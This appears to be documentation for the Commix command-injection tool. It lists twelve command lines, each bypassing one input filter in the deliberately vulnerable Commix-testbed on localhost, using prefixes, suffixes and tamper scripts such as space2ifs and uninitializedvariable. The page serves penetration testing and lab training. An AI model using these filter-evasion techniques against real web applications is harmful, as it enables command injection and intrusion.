**_Note: The following filters bypasses are based on [dockerized version](https://hub.docker.com/repository/docker/commixproject/commix-testbed) of Commix-testbed._**

1. *Filter [lax_domain_name.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/lax_domain_name.php" --data="addr=127.0.0.1" --prefix="a.b.c" --suffix="d.e.f"`

2. *Filter [nested_quotes.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/nested_quotes.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/nested_quotes.php" --data="addr=127.0.0.1" --prefix="\"" --suffix="\""`

3. *Filter [no_space.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_space.php" --data="addr=127.0.0.1" --tamper="space2ifs"`

4. *Filter [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php" --data="addr=127.0.0.1" --technique=f --web-root="/var/www/commix-testbed.com/public_html/" --tamper="space2htab"`

5. *Filter [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php" --data="addr=127.0.0.1" --technique=f --web-root="/var/www/commix-testbed.com/public_html/" --tamper="space2htab"`

6. *Filter [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php" --data="addr=127.0.0.1" --technique=f --web-root="/var/www/commix-testbed.com/public_html/" --tamper="space2htab"`

7. *Filter [no_white_chars.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars.php" --data="addr=127.0.0.1" --tamper="space2ifs"`

8. *Filter [no_white_chars_start_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars_start_alphanum.php" --data="addr=127.0.0.1" --tamper="space2ifs" --prefix="abc"`

9. *Filter [no_white_chars_stop_alnum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars_stop_alnum.php" --data="addr=127.0.0.1" --tamper="space2ifs"`

10. *Filter [simple_stop_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/simple_stop_alphanum.php" --data="addr=127.0.0.1" --prefix="abc"`

11. *Filter [simple_start_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/simple_start_alphanum.php" --data="addr=127.0.0.1"`

12. *Filter [multiple_os_commands_blacklisting.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/multiple_os_commands_blacklisting.php) bypass:*

`python commix.py --url="http://127.0.0.1/scenarios/filters/multiple_os_commands_blacklisting.php" --data="addr=127.0.0.1" --tamper="uninitializedvariable"`